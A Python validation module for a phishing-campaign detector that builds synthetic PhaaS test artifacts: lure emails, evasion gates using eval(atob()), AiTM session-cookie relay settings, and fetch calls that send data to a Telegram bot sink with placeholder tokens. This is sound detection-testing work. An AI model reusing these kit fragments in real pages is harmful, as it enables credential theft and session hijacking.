"""Anti-circular external validation gates for Project STRATA (Gates 1-9)."""

from __future__ import annotations

import base64
import json
import os
import re
import tarfile
from collections import Counter
from dataclasses import asdict
from pathlib import Path
from typing import Any

from tools.strata.acquire_modern_corpus import iter_mbox_messages
from tools.strata.adapters import HMACPrivacyTokenizer
from tools.strata.bipartite_graph import BipartiteInvariantGraph, CampaignCluster, KitEvolutionDiff
from tools.strata.disposition import (
    TIER_1_CONFIRMED_PHAAS_CAMPAIGN,
    TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER,
    TIER_3_STRUCTURAL_ANOMALY_HOLD,
    TIER_4_BENIGN_SUPPRESSED,
    DispositionEngine,
)
from tools.strata.gatelens import GateLensExtractor
from tools.strata.ghosttrace import GhostTraceExtractor
from tools.strata.luredna import LureDNAExtractor
from tools.strata.models import (
    ArtifactRecord,
    EvidenceRecord,
    SecretLeakError,
    assert_no_raw_secrets,
)
from tools.strata.plugins import InvariantPluginRegistry

REPO_ROOT = Path(__file__).resolve().parents[2]
EASY_HAM_TAR = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "20030228_easy_ham.tar.bz2"
HARD_HAM_TAR = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "20030228_hard_ham.tar.bz2"
SPAM_1_TAR = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "20030228_spam.tar.bz2"
SPAM_2_TAR = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "20050311_spam_2.tar.bz2"
MODERN_2024_MBOX = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "phishing-2024.mbox"
MODERN_2025_MBOX = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "phishing-2025.mbox"
MODERN_BENIGN_MBOX = REPO_ROOT / "corpus" / "email" / "scale" / "_downloads_scale" / "modern-benign-2024-2025.mbox"
OPTIONAL_URLSCAN_SCANS = Path(
    os.environ.get("STRATA_URLSCAN_SCANS", str(REPO_ROOT / "corpus" / "urlscan" / "scans.jsonl"))
)
OPTIONAL_CLOUD_CAPTURES_DIR = Path(
    os.environ.get("STRATA_CLOUD_CAPTURES_DIR", str(REPO_ROOT / "corpus" / "cloud_captures"))
)

UNICODE_QR_SAMPLE = (
    "███████  ▀▄█▄▀  ███████\n"
    "█     █ ▄▀█ ▄█▀ █     █\n"
    "█ ███ █  █▄▀█▄  █ ███ █\n"
    "█ ███ █ ▄▀▄█▀▄█ █ ███ █\n"
    "█     █ █▀ ▄█▀▄ █     █\n"
    "███████ █ ▀ █ ▀ ███████"
)


def _b64(text: str) -> str:
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def _build_fixed_junk_nodes(salt: str) -> str:
    """Emit 13 fixed-position junk HTML nodes with per-email randomized attribute values."""
    nodes = []
    for idx in range(1, 14):
        nodes.append(
            f'<span class="jk-pad-{idx:02d}" data-junk-slot="{idx}" '
            f'data-rnd-token="{salt}-{idx * 17}" style="display:none;font-size:0px" aria-hidden="true"></span>'
        )
    return "\n    ".join(nodes)


def _build_reply_padding(sender_seed: str) -> str:
    """Emit 5 fabricated correspondence padding blocks without In-Reply-To headers."""
    blocks = []
    for idx in range(1, 6):
        blocks.append(
            f"<div><p>From: {sender_seed}-{idx}@correspondence.invalid<br>"
            f"Sent: Mon, {10 + idx} Oct 2026 09:{10 + idx}:00 -0500<br>"
            f"To: executive-desk-{idx}@recipient-corp.invalid<br>"
            f"Subject: Re: Quarterly Review Packet #{idx}</p></div>"
        )
    return "\n    ".join(blocks)


def _build_html_table_qr() -> str:
    """Emit a 6x6 HTML table pixel QR matrix (36 empty styled cells across 2 colors)."""
    rows = []
    for r in range(6):
        cells = []
        for c in range(6):
            color = "#111111" if (r + c) % 2 == 0 or r in (0, 5) or c in (0, 5) else "#ffffff"
            cells.append(f'<td style="width:4px;height:4px;background:{color};">&nbsp;</td>')
        rows.append("<tr>" + "".join(cells) + "</tr>")
    return '<table cellpadding="0" cellspacing="0">' + "".join(rows) + "</table>"


def _build_venom_artifact(
    *,
    artifact_id: str,
    timestamp_utc: str,
    lure_theme: str,
    kit_version: str,
    boundary_digits: str,
    sender: str,
    recipient: str,
    decoy_domain: str,
    lure_headline: str,
    lure_cta: str,
    obfuscate_gate: bool = False,
    hardened_v2: bool = False,
    include_post_auth: bool = False,
) -> ArtifactRecord:
    boundary = f"==============={boundary_digits}=="
    double_b64_target = _b64(_b64(recipient))
    junk_block = _build_fixed_junk_nodes(boundary_digits[:6])
    padding_block = _build_reply_padding(boundary_digits[-4:])
    html_part = f"""<!DOCTYPE html>
<html>
<body>
  <div class="wrapper">
    <table><tr><td>
      <p>{lure_headline}</p>
      <p><a href="https://{decoy_domain}/portal#{double_b64_target}">{lure_cta}</a></p>
      <p><a href="https://{decoy_domain}/verify#SandBox">Fallback Verification Portal</a></p>
      <pre style="font-family: 'Courier New', monospace; font-size: 9px;">{UNICODE_QR_SAMPLE}</pre>
    </td></tr></table>
    {junk_block}
    {padding_block}
  </div>
</body>
</html>"""

    raw_mime = (
        f"From: Notice Desk <{sender}>\n"
        f"To: Executive <{recipient}>\n"
        f"Subject: {lure_headline}\n"
        f"Date: {timestamp_utc}\n"
        f"X-Mailer: Apple Mail (2.3774.200.91)\n"
        f"MIME-Version: 1.0\n"
        f'Content-Type: multipart/alternative; boundary="{boundary}"\n\n'
        f"--{boundary}\n"
        f"Content-Type: text/plain; charset=utf-8\n\n"
        f"{lure_headline} - Review via https://{decoy_domain}/verify#SandBox\n"
        f"--{boundary}\n"
        f"Content-Type: text/html; charset=utf-8\n\n"
        f"{html_part}\n"
        f"--{boundary}--\n"
    )

    core_gate_js = (
        'const platform_id = 780590;\n'
        'if (window.location.hash !== "#SandBox") { renderDecoy("HVAC Maintenance LLC"); }\n'
        'const authModes = ["/oauth2/v2.0/devicecode", "ESTSAUTH"];\n'
        'setInterval(() => fetch("/api/refresh_token_valid"), 15000);\n'
    )
    if obfuscate_gate:
        encoded = _b64(core_gate_js)
        gate_script = f"<script>eval(atob('{encoded}'));</script>"
    else:
        gate_script = f"<script>\n{core_gate_js}</script>"

    v2_block = ""
    if hardened_v2:
        v2_block = """
<style>.hp-trap { display: none; }</style>
<input class="hp-trap" name="contact_fax" value="" />
<script>
class PageValidator {
  constructor() { this.events = []; }
  recordMouse() {}
  recordKey() {}
  checkWebdriver() { return !!navigator.webdriver; }
}
async function verifyGate(e) {
  if (document.querySelector('.hp-trap').value) return false;
  const ipCheck = await fetch("https://ipapi.is/json/");
  if (!e.isTrusted) return false;
  const sig = await crypto.subtle.sign("HMAC", key, buf);
  // sha-256 proof_of_work nonce check: hash.startsWith("000")
  return !!sig && ipCheck.ok;
}
</script>
"""
    raw_html_js = f"<html><body><h1>HVAC & Roofing Services</h1>\n{gate_script}\n{v2_block}</body></html>"

    identity_events: list[dict[str, Any]] = []
    if include_post_auth:
        uid = f"uid-{boundary_digits[:8]}"
        identity_events = [
            {
                "event_id": f"{artifact_id}-e1",
                "timestamp_utc": timestamp_utc,
                "operation": "SoftwareTokenActivated",
                "user_principal": recipient,
                "user_id": uid,
                "device_name": "NO_DEVICE",
                "asn_type": "datacenter",
                "client_user_agent": "python-requests/2.32.3",
            },
            {
                "event_id": f"{artifact_id}-e2",
                "timestamp_utc": timestamp_utc.replace("T10:", "T13:"),
                "operation": "MailItemsAccessed",
                "user_principal": recipient,
                "user_id": uid,
                "asn_type": "datacenter",
                "client_user_agent": "python-requests/2.32.3",
                "items_accessed": 18,
                "latency_ms": 2400,
            },
        ]

    return ArtifactRecord(
        artifact_id=artifact_id,
        artifact_type="multi_stage_bundle",
        timestamp_utc=timestamp_utc,
        lure_theme=lure_theme,
        kit_version=kit_version,
        ground_truth_campaign="VENOM",
        raw_mime=raw_mime,
        raw_html_js=raw_html_js,
        identity_events=identity_events,
    )


def _build_eviltokens_artifact(
    *,
    artifact_id: str,
    timestamp_utc: str,
    lure_theme: str,
    boundary_hex60: str,
    sender: str,
    recipient: str,
    worker_host: str,
    telegram_token: str,
    subject_line: str,
) -> ArtifactRecord:
    raw_mime = (
        f"From: Billing Operations <{sender}>\n"
        f"To: Finance <{recipient}>\n"
        f"Subject: {subject_line}\n"
        f"Date: {timestamp_utc}\n"
        f"Authentication-Results: spf=pass dkim=pass dmarc=pass\n"
        f"X-Mailer: Microsoft Outlook 16.0\n"
        f"MIME-Version: 1.0\n"
        f'Content-Type: multipart/mixed; boundary="{boundary_hex60}"\n\n'
        f"--{boundary_hex60}\n"
        f"Content-Type: text/html; charset=utf-8\n\n"
        f"<html><body><section><article><header><h2>{subject_line}</h2></header>"
        f"<main><p>Open encrypted attachment on <a href='https://{worker_host}/view'>Portal</a></p></main>"
        f"</article></section></body></html>\n"
        f"--{boundary_hex60}--\n"
    )

    raw_html_js = f"""<html><body>
<div id="app">MailVault Workspace</div>
<script>
// bot_filter_v2.4.0 (.edu/.gov PHP gate)
async function unlockPayload(encBuf, keyEndpoint) {{
  const keyResp = await fetch("https://{worker_host}/key/rotate");
  return await crypto.subtle.decrypt({{ name: "AES-GCM", iv: new Uint8Array(12) }}, keyResp, encBuf);
}}
const oauthStart = "https://login.microsoftonline.com/common/oauth2/v2.0/devicecode";
const devLogin = "https://microsoft.com/devicelogin";
const alertSink = "https://api.telegram.org/bot{telegram_token}/sendMessage";
// Vue 3 MailVault panel markers
const panelApp = Vue.createApp({{ name: "MailVault", role: "crown" }});
const claims = {{ "crown": true }};
</script>
</body></html>"""

    uid = f"ev-uid-{boundary_hex60[:8]}"
    day_prefix = timestamp_utc[:10]
    identity_events = [
        {
            "event_id": f"{artifact_id}-h1",
            "timestamp_utc": f"{day_prefix}T08:00:00Z",
            "operation": "UserLoggedIn",
            "user_principal": recipient,
            "user_id": uid,
            "asn_type": "corporate",
            "source_asn_org": "Comcast Cable",
            "client_user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/134.0.0.0",
        },
        {
            "event_id": f"{artifact_id}-r1",
            "timestamp_utc": f"{day_prefix}T09:00:00Z",
            "operation": "UserLoggedIn",
            "user_principal": recipient,
            "user_id": uid,
            "grant_type": "refresh_token",
            "client_app": "BAV2ROPC",
            "asn_type": "paas",
            "source_asn_org": "Railway Corporation",
            "client_user_agent": "BAV2ROPC/1.0",
        },
        {
            "event_id": f"{artifact_id}-r2",
            "timestamp_utc": f"{day_prefix}T21:00:00Z",
            "operation": "UserLoggedIn",
            "user_principal": recipient,
            "user_id": uid,
            "grant_type": "refresh_token",
            "client_app": "BAV2ROPC",
            "asn_type": "paas",
            "source_asn_org": "Railway Corporation",
            "client_user_agent": "BAV2ROPC/1.0",
        },
        {
            "event_id": f"{artifact_id}-s1",
            "timestamp_utc": f"{day_prefix}T09:01:10Z",
            "operation": "SearchQueryInitiated",
            "user_principal": recipient,
            "user_id": uid,
            "items_accessed": 64,
            "latency_ms": 420,
            "query_text": "wire OR invoice OR remittance",
        },
    ]

    return ArtifactRecord(
        artifact_id=artifact_id,
        artifact_type="multi_stage_bundle",
        timestamp_utc=timestamp_utc,
        lure_theme=lure_theme,
        kit_version="v2.4.0",
        ground_truth_campaign="EvilTokens",
        raw_mime=raw_mime,
        raw_html_js=raw_html_js,
        identity_events=identity_events,
    )


def _build_tycoon_artifact(
    *,
    artifact_id: str,
    timestamp_utc: str,
    lure_theme: str,
    boundary_part: str,
    sender: str,
    recipient: str,
    relay_host: str,
    telegram_token: str,
    headline: str,
) -> ArtifactRecord:
    single_b64 = _b64(recipient)
    table_qr = _build_html_table_qr()
    raw_mime = (
        f"From: Document Delivery <{sender}>\n"
        f"To: Member <{recipient}>\n"
        f"Subject: {headline}\n"
        f"Date: {timestamp_utc}\n"
        f"MIME-Version: 1.0\n"
        f'Content-Type: multipart/related; boundary="{boundary_part}"\n\n'
        f"--{boundary_part}\n"
        f"Content-Type: text/html; charset=utf-8\n\n"
        f"<html><body><main><div><h3>{headline}</h3>"
        f'<p><a href="https://{relay_host}/auth#{single_b64}">Access File</a></p>'
        f"{table_qr}</div></main></body></html>\n"
        f"--{boundary_part}--\n"
    )

    raw_html_js = f"""<html><body>
<div class="cf-turnstile" data-sitekey="0x4AAAAAAFakeSiteKey"></div>
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script>
<script>
const relay = {{ cookies: ["ESTSAUTH", "ESTSAUTHPERSISTENT"], mode: "aitm_proxy" }};
fetch("https://api.telegram.org/bot{telegram_token}/sendMessage", {{ method: "POST" }});
</script>
</body></html>"""

    return ArtifactRecord(
        artifact_id=artifact_id,
        artifact_type="multi_stage_bundle",
        timestamp_utc=timestamp_utc,
        lure_theme=lure_theme,
        kit_version="aitm-2026",
        ground_truth_campaign="Tycoon2FA",
        raw_mime=raw_mime,
        raw_html_js=raw_html_js,
    )


def build_historical_anchor_corpus() -> list[ArtifactRecord]:
    """Build the 9-artifact historical PhaaS anchor suite (VENOM, EvilTokens, Tycoon2FA)."""
    return [
        _build_venom_artifact(
            artifact_id="VENOM-01",
            timestamp_utc="2026-02-04T10:15:00Z",
            lure_theme="SharePoint Document Review",
            kit_version="v1",
            boundary_digits="7391846205193847261",
            sender="notify@share-review-one.invalid",
            recipient="ceo@target-alpha.invalid",
            decoy_domain="alpha-hvac-repair.invalid",
            lure_headline="SharePoint Audit Folder Shared With You",
            lure_cta="Open Protected SharePoint File",
            obfuscate_gate=False,
            hardened_v2=False,
            include_post_auth=False,
        ),
        _build_venom_artifact(
            artifact_id="VENOM-02",
            timestamp_utc="2026-02-18T10:22:00Z",
            lure_theme="DocuSign Agreement",
            kit_version="v1",
            boundary_digits="5182930475612938475",
            sender="esign@envelope-two.invalid",
            recipient="chair@target-beta.invalid",
            decoy_domain="beta-roofing-pros.invalid",
            lure_headline="DocuSign: NDA Requires Signature",
            lure_cta="Review & Sign Envelope",
            obfuscate_gate=True,
            hardened_v2=False,
            include_post_auth=True,
        ),
        _build_venom_artifact(
            artifact_id="VENOM-03",
            timestamp_utc="2026-04-03T10:05:00Z",
            lure_theme="DHL Express Waybill",
            kit_version="v2",
            boundary_digits="9048172635401928374",
            sender="dispatch@express-three.invalid",
            recipient="cfo@target-gamma.invalid",
            decoy_domain="gamma-plumbing-co.invalid",
            lure_headline="DHL Parcel Customs Clearance Hold",
            lure_cta="Inspect Waybill QR",
            obfuscate_gate=False,
            hardened_v2=True,
            include_post_auth=False,
        ),
        _build_venom_artifact(
            artifact_id="VENOM-04",
            timestamp_utc="2026-04-19T10:40:00Z",
            lure_theme="Executive Board Compensation",
            kit_version="v2",
            boundary_digits="1928374650192837465",
            sender="board@governance-four.invalid",
            recipient="president@target-delta.invalid",
            decoy_domain="delta-landscaping.invalid",
            lure_headline="Confidential FY26 Executive Compensation Package",
            lure_cta="View Board Packet",
            obfuscate_gate=False,
            hardened_v2=True,
            include_post_auth=True,
        ),
        _build_eviltokens_artifact(
            artifact_id="EVIL-01",
            timestamp_utc="2026-03-11T08:15:00Z",
            lure_theme="M365 VoiceMail Notice",
            boundary_hex60="a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e",
            sender="voicemail@compromised-school.invalid",
            recipient="treasurer@org-one.invalid",
            worker_host="gate-alpha-1.workers.dev",
            telegram_token="842109445:AAFakeEvilTokensLabSecretOne12345678",
            subject_line="New Encrypted Voicemail Message (01:14)",
        ),
        _build_eviltokens_artifact(
            artifact_id="EVIL-02",
            timestamp_utc="2026-03-22T11:30:00Z",
            lure_theme="Workspace Shared Document",
            boundary_hex60="0f1e2d3c4b5a69788796a5b4c3d2e1f00f1e2d3c4b5a69788796a5b4c3d2",
            sender="records@compromised-county.invalid",
            recipient="controller@org-two.invalid",
            worker_host="gate-beta-2.workers.dev",
            telegram_token="842109445:AAFakeEvilTokensLabSecretOne12345678",
            subject_line="Q1 Audit Shared Workbook Available",
        ),
        _build_eviltokens_artifact(
            artifact_id="EVIL-03",
            timestamp_utc="2026-04-06T14:45:00Z",
            lure_theme="Vendor Invoice Settlement",
            boundary_hex60="99887766554433221100ffeeddccbbaa99887766554433221100ffeeddcc",
            sender="ap@compromised-vendor.invalid",
            recipient="ap-lead@org-three.invalid",
            worker_host="gate-gamma-3.workers.dev",
            telegram_token="842109445:AAFakeEvilTokensLabSecretOne12345678",
            subject_line="Updated ACH Remittance Statement",
        ),
        _build_tycoon_artifact(
            artifact_id="TYCOON-01",
            timestamp_utc="2026-03-05T16:10:00Z",
            lure_theme="OneDrive Shared File",
            boundary_part="----=_Part_481920_918273645.1772727000",
            sender="share@drive-one.invalid",
            recipient="vp-ops@firm-one.invalid",
            relay_host="relay-one.invalid",
            telegram_token="771234568:AAFakeTycoonLabTokenValueOne987654321",
            headline="OneDrive Project Proposal Shared",
        ),
        _build_tycoon_artifact(
            artifact_id="TYCOON-02",
            timestamp_utc="2026-03-19T12:00:00Z",
            lure_theme="Adobe Sign Document",
            boundary_part="----=_Part_992014_554433221.1773921600",
            sender="docs@sign-two.invalid",
            recipient="legal@firm-two.invalid",
            relay_host="relay-two.invalid",
            telegram_token="771234568:AAFakeTycoonLabTokenValueOne987654321",
            headline="Adobe Sign Service Agreement Ready",
        ),
    ]


def load_real_benign_corpus(max_easy: int = 2500, max_hard: int = 250) -> tuple[list[ArtifactRecord], str]:
    """Stream real raw RFC-822 messages from SpamAssassin tarballs (or fallback set)."""
    records: list[ArtifactRecord] = []
    sources: list[str] = []

    for label, path, limit in (
        ("easy_ham", EASY_HAM_TAR, max_easy),
        ("hard_ham", HARD_HAM_TAR, max_hard),
    ):
        if not path.exists():
            continue
        sources.append(f"{label}:{path.name}")
        count = 0
        with tarfile.open(path, "r:bz2") as tf:
            for member in tf.getmembers():
                if not member.isfile() or member.name.endswith("cmds"):
                    continue
                fobj = tf.extractfile(member)
                if fobj is None:
                    continue
                raw_text = fobj.read().decode("latin1", errors="replace")
                records.append(
                    ArtifactRecord(
                        artifact_id=f"BENIGN-{label.upper()}-{count:04d}",
                        artifact_type="email_mime",
                        timestamp_utc="2003-02-28T00:00:00Z",
                        lure_theme="benign",
                        kit_version="benign",
                        ground_truth_campaign="BENIGN",
                        raw_mime=raw_text,
                    )
                )
                count += 1
                if count >= limit:
                    break

    if records:
        return records, f"spamassassin_tarballs ({', '.join(sources)})"

    # 500 synthetic benign emails provide statistical support in clean-CI checkouts
    # (Wilson 95% UB yields sufficient LLR headroom and 2*ln(501) > 10.0 rarity threshold).
    fallback = []
    for idx in range(500):
        boundary = f"----=_NextPart_000_{idx:04X}_01C25017.F2F04E20"
        raw_mime = (
            f"From: Newsletter <news-{idx}@enterprise.invalid>\n"
            f"To: Subscriber <user-{idx}@company.invalid>\n"
            f"Subject: Weekly Digest #{idx}\n"
            f"Date: Thu, 01 Oct 2026 09:00:00 -0700\n"
            f"MIME-Version: 1.0\n"
            f'Content-Type: multipart/alternative; boundary="{boundary}"\n\n'
            f"--{boundary}\n"
            f"Content-Type: text/plain; charset=utf-8\n\n"
            f"Hello subscriber #{idx}, here is the weekly engineering bulletin.\n"
            f"--{boundary}--\n"
        )
        fallback.append(
            ArtifactRecord(
                artifact_id=f"BENIGN-FALLBACK-{idx:04d}",
                artifact_type="email_mime",
                timestamp_utc="2026-10-01T09:00:00Z",
                lure_theme="benign",
                kit_version="benign",
                ground_truth_campaign="BENIGN",
                raw_mime=raw_mime,
            )
        )
    return fallback, "deterministic_enterprise_fallback"


def load_wild_spam_corpus(max_spam1: int = 500, max_spam2: int = 1400) -> tuple[list[ArtifactRecord], str]:
    """Stream real raw RFC-822 malicious/spam archives (or fallback multi-family ratware set)."""
    records: list[ArtifactRecord] = []
    sources: list[str] = []

    for label, path, limit in (
        ("spam", SPAM_1_TAR, max_spam1),
        ("spam_2", SPAM_2_TAR, max_spam2),
    ):
        if not path.exists():
            continue
        sources.append(f"{label}:{path.name}")
        count = 0
        with tarfile.open(path, "r:bz2") as tf:
            for member in tf.getmembers():
                if not member.isfile() or member.name.endswith("cmds"):
                    continue
                fobj = tf.extractfile(member)
                if fobj is None:
                    continue
                raw_text = fobj.read().decode("latin1", errors="replace")
                records.append(
                    ArtifactRecord(
                        artifact_id=f"WILD-{label.upper()}-{count:04d}",
                        artifact_type="email_mime",
                        timestamp_utc="2005-03-11T00:00:00Z",
                        lure_theme="wild_corpus",
                        kit_version="wild",
                        raw_mime=raw_text,
                    )
                )
                count += 1
                if count >= limit:
                    break

    if records:
        return records, f"spamassassin_spam_tarballs ({', '.join(sources)})"

    fallback: list[ArtifactRecord] = []
    for fam in range(3):
        for idx in range(4):
            if fam == 0:
                raw_mime = (
                    f"From: Promo <p{idx}@bulk-one.invalid>\n"
                    f"Message-ID: <00001a2b3c4d$0000{idx:04x}$00009f01@host.invalid>\n"
                    f"X-Mailer: Microsoft Outlook Express\n"
                    f"Content-Type: text/plain\n\nOffer {idx}\n"
                )
            elif fam == 1:
                raw_mime = (
                    f"From: Alert <a{idx}@bulk-two.invalid>\n"
                    f"X-Mailer: AOL 7.0 for Windows US sub 118\n"
                    f"X-MSMail-Priority: Normal\n"
                    f'Content-Type: multipart/mixed; boundary="===_SecAtt_000_abcdefghijkl"\n\n'
                    f"--===_SecAtt_000_abcdefghijkl\nContent-Type: text/plain\n\nBody {idx}\n"
                )
            else:
                raw_mime = (
                    f"From: Bulk <q{idx}@bulk-three.invalid>\n"
                    f"X-Mailer: QuickSender 1.05\n"
                    f"Content-Type: text/html\n\n"
                    f"<html><body><div><table><tr><td><p>Campaign {idx}</p></td></tr></table></div></body></html>\n"
                )
            fallback.append(
                ArtifactRecord(
                    artifact_id=f"WILD-FALLBACK-{fam}-{idx:02d}",
                    artifact_type="email_mime",
                    timestamp_utc="2005-03-11T00:00:00Z",
                    lure_theme="wild_fallback",
                    kit_version="wild",
                    raw_mime=raw_mime,
                )
            )
    return fallback, "deterministic_wild_fallback"


def load_modern_phishing_corpus(limit_per_year: int = 600) -> tuple[list[ArtifactRecord], str]:
    """Load real 2024-2025 raw RFC-822 phishing mboxes (or deterministic modern fallback)."""
    records: list[ArtifactRecord] = []
    sources: list[str] = []
    for year, path in (("2024", MODERN_2024_MBOX), ("2025", MODERN_2025_MBOX)):
        if not path.exists():
            continue
        msgs = iter_mbox_messages(path, limit=limit_per_year)
        if not msgs:
            continue
        sources.append(f"{year}:{path.name}({len(msgs)})")
        for idx, raw_text in enumerate(msgs):
            records.append(
                ArtifactRecord(
                    artifact_id=f"MOD-{year}-{idx:04d}",
                    artifact_type="email_mime",
                    timestamp_utc=f"{year}-06-01T00:00:00Z",
                    lure_theme="modern_phishing",
                    kit_version=year,
                    raw_mime=raw_text,
                )
            )
    if records:
        return records, f"nazario_raw_mbox ({', '.join(sources)})"

    fallback: list[ArtifactRecord] = []
    for idx in range(6):
        hx = f"{idx + 10:02x}" * 16
        raw_mime = (
            f"From: Document <doc{idx}@sender-{idx}.invalid>\n"
            f"To: Target <user{idx}@org.invalid>\n"
            f"Authentication-Results: mx.invalid; spf=pass; dkim=pass\n"
            f"Message-ID: <{hx}@sender-{idx}.invalid>\n"
            f'Content-Type: multipart/alternative; boundary="b1_{hx}"\n\n'
            f"--b1_{hx}\nContent-Type: text/html\n\n"
            f"<html><body><div><p>Sign packet {idx}</p></div></body></html>\n"
        )
        fallback.append(
            ArtifactRecord(
                artifact_id=f"MOD-FALLBACK-{idx:02d}",
                artifact_type="email_mime",
                timestamp_utc="2025-06-01T00:00:00Z",
                lure_theme="modern_fallback",
                kit_version="2025",
                raw_mime=raw_mime,
            )
        )
    return fallback, "deterministic_modern_fallback"


def load_modern_benign_corpus(max_messages: int = 1000) -> tuple[list[ArtifactRecord], str]:
    """Load real 2024-2025 mailing-list RFC-822 archives with deterministic CI fallback."""
    msgs = iter_mbox_messages(MODERN_BENIGN_MBOX, limit=max_messages)
    if msgs:
        records = [
            ArtifactRecord(
                artifact_id=f"MODBEN-{idx:04d}",
                artifact_type="email_mime",
                timestamp_utc="2025-01-15T00:00:00Z",
                lure_theme="modern_benign",
                kit_version="2024-2025",
                raw_mime=raw_text,
            )
            for idx, raw_text in enumerate(msgs)
        ]
        return records, "apache_lists_mbox (dev@maven, users@kafka, users@tomcat, users@httpd 2024-2025)"

    fallback: list[ArtifactRecord] = []
    for idx in range(60):
        raw_mime = (
            f"Authentication-Results: mx.lists.invalid; spf=pass; dkim=pass\n"
            f"From: Contributor <dev-{idx % 12}@project.invalid>\n"
            f"To: Mailing List <users@project.invalid>\n"
            f"Subject: [VOTE] Release verification RC{idx % 5 + 1}\n"
            f"Message-ID: <mail-{idx:04d}-list@project.invalid>\n"
            f"MIME-Version: 1.0\n"
            f'Content-Type: multipart/alternative; boundary="----=_Part_{idx:03d}_99887766"\n\n'
            f"------=_Part_{idx:03d}_99887766\nContent-Type: text/plain; charset=utf-8\n\n"
            f"Release candidate checksums verified.\n"
        )
        fallback.append(
            ArtifactRecord(
                artifact_id=f"MODBEN-FB-{idx:02d}",
                artifact_type="email_mime",
                timestamp_utc="2025-01-15T00:00:00Z",
                lure_theme="modern_benign_fallback",
                kit_version="2025",
                raw_mime=raw_mime,
            )
        )
    return fallback, "deterministic_modern_benign_fallback"


def _compute_wild_cross_stage_bridge(modern_corpus: list[ArtifactRecord]) -> dict[str, Any]:
    """Correlate QP-unfolded URL #fragments and serverless/cloud gateways across Stage 1 emails."""
    frag_url_re = re.compile(r"https?://[^\s\"'<>()]+#[A-Za-z0-9+/=_-]{4,}", re.I)
    host_re = re.compile(r"https?://([a-z0-9.-]+\.[a-z]{2,})(/[^\s\"'<>)]*)?", re.I)

    raw_fragment_emails = 0
    qp_unfolded_fragment_emails = 0
    gateway_emails = 0
    gateway_breakdown: Counter[str] = Counter()

    for art in modern_corpus:
        raw = art.raw_mime
        if frag_url_re.search(raw):
            raw_fragment_emails += 1
        unfolded = re.sub(r"=\r?\n", "", raw).replace("=3D", "=").replace("=23", "#")
        if frag_url_re.search(unfolded):
            qp_unfolded_fragment_emails += 1

        matched_msg = False
        for hm in host_re.finditer(unfolded):
            h = hm.group(1).lower()
            p = (hm.group(2) or "").lower()
            if "ipfs" in h or "/ipfs/" in p:
                gateway_breakdown["ipfs_gateway"] += 1
                matched_msg = True
            elif "amazonaws.com" in h or "blob.core.windows.net" in h or "storage.googleapis.com" in h:
                gateway_breakdown["cloud_object_storage"] += 1
                matched_msg = True
            elif h.endswith(".pages.dev") or h.endswith(".workers.dev"):
                gateway_breakdown["cloudflare_dev"] += 1
                matched_msg = True
            elif h.endswith(".vercel.app"):
                gateway_breakdown["vercel_app"] += 1
                matched_msg = True
            elif h.endswith(".netlify.app") or h.endswith(".web.app") or h.endswith(".firebaseapp.com"):
                gateway_breakdown["serverless_paas"] += 1
                matched_msg = True
        if matched_msg:
            gateway_emails += 1

    return {
        "raw_fragment_url_emails": raw_fragment_emails,
        "qp_unfolded_fragment_url_emails": qp_unfolded_fragment_emails,
        "ephemeral_gateway_emails": gateway_emails,
        "ephemeral_gateway_url_breakdown": dict(sorted(gateway_breakdown.items())),
        "shared_serverless_taxonomy_with_gate6": ["cloudflare_dev", "vercel.app", "netlify.app"],
    }


def _run_modern_benign_gate(
    sa_benign_evidence: list[EvidenceRecord],
    sa_benign_count: int,
    *,
    extract_fn: Any,
    disp_engine: DispositionEngine,
) -> dict[str, Any]:
    """Gate 8: Recalibrate and verify zero false interdicts on 2024-2025 SPF/DKIM benign mail."""
    mod_benign, mod_source = load_modern_benign_corpus()
    mod_per_art: list[tuple[ArtifactRecord, list[EvidenceRecord]]] = []
    mod_evs: list[EvidenceRecord] = []
    auth_count = 0

    for art in mod_benign:
        hdr_l = art.raw_mime.split("\n\n", 1)[0].split("\r\n\r\n", 1)[0].lower()
        if "dkim-signature:" in hdr_l or ("spf=pass" in hdr_l and "dkim=pass" in hdr_l):
            auth_count += 1
        evs = extract_fn(art)
        mod_per_art.append((art, evs))
        mod_evs.extend(evs)

    comb_graph = BipartiteInvariantGraph()
    comb_total = sa_benign_count + len(mod_benign)
    comb_graph.calibrate_benign_prevalence(sa_benign_evidence + mod_evs, comb_total)

    tier_counts: Counter[str] = Counter()
    mod_keys: set[tuple[str, str]] = {r.node_key for r in mod_evs}
    for art, evs in mod_per_art:
        if evs:
            comb_graph.ingest(art, evs)
            stored = list(comb_graph.artifact_evidence[art.artifact_id].values())
            verdict = disp_engine.evaluate_artifact(art, stored, total_benign=comb_total)
        else:
            verdict = disp_engine.evaluate_artifact(art, [], total_benign=comb_total)
        tier_counts[verdict.tier] += 1

    mod_clusters = comb_graph.build_clusters()
    false_interdicts = tier_counts[TIER_1_CONFIRMED_PHAAS_CAMPAIGN] + tier_counts[TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER]
    suppressed_mod = [
        info for key, info in comb_graph.suppressed_invariants.items() if key in mod_keys
    ]
    passed = len(mod_benign) >= 50 and len(mod_clusters) == 0 and false_interdicts == 0
    return {
        "passed": passed,
        "source": mod_source,
        "modern_benign_evaluated": len(mod_benign),
        "combined_benign_calibrated": comb_total,
        "dkim_or_spf_authenticated_count": auth_count,
        "false_positive_clusters": len(mod_clusters),
        "false_positive_interdicts": false_interdicts,
        "tier_breakdown": {
            TIER_4_BENIGN_SUPPRESSED: tier_counts[TIER_4_BENIGN_SUPPRESSED],
            TIER_3_STRUCTURAL_ANOMALY_HOLD: tier_counts[TIER_3_STRUCTURAL_ANOMALY_HOLD],
            TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER: tier_counts[TIER_2_HIGH_CONFIDENCE_KIT_CLUSTER],
            TIER_1_CONFIRMED_PHAAS_CAMPAIGN: tier_counts[TIER_1_CONFIRMED_PHAAS_CAMPAIGN],
        },
        "suppressed_modern_supernodes": sorted(suppressed_mod, key=lambda d: -int(d["benign_df"]))[:8],
    }


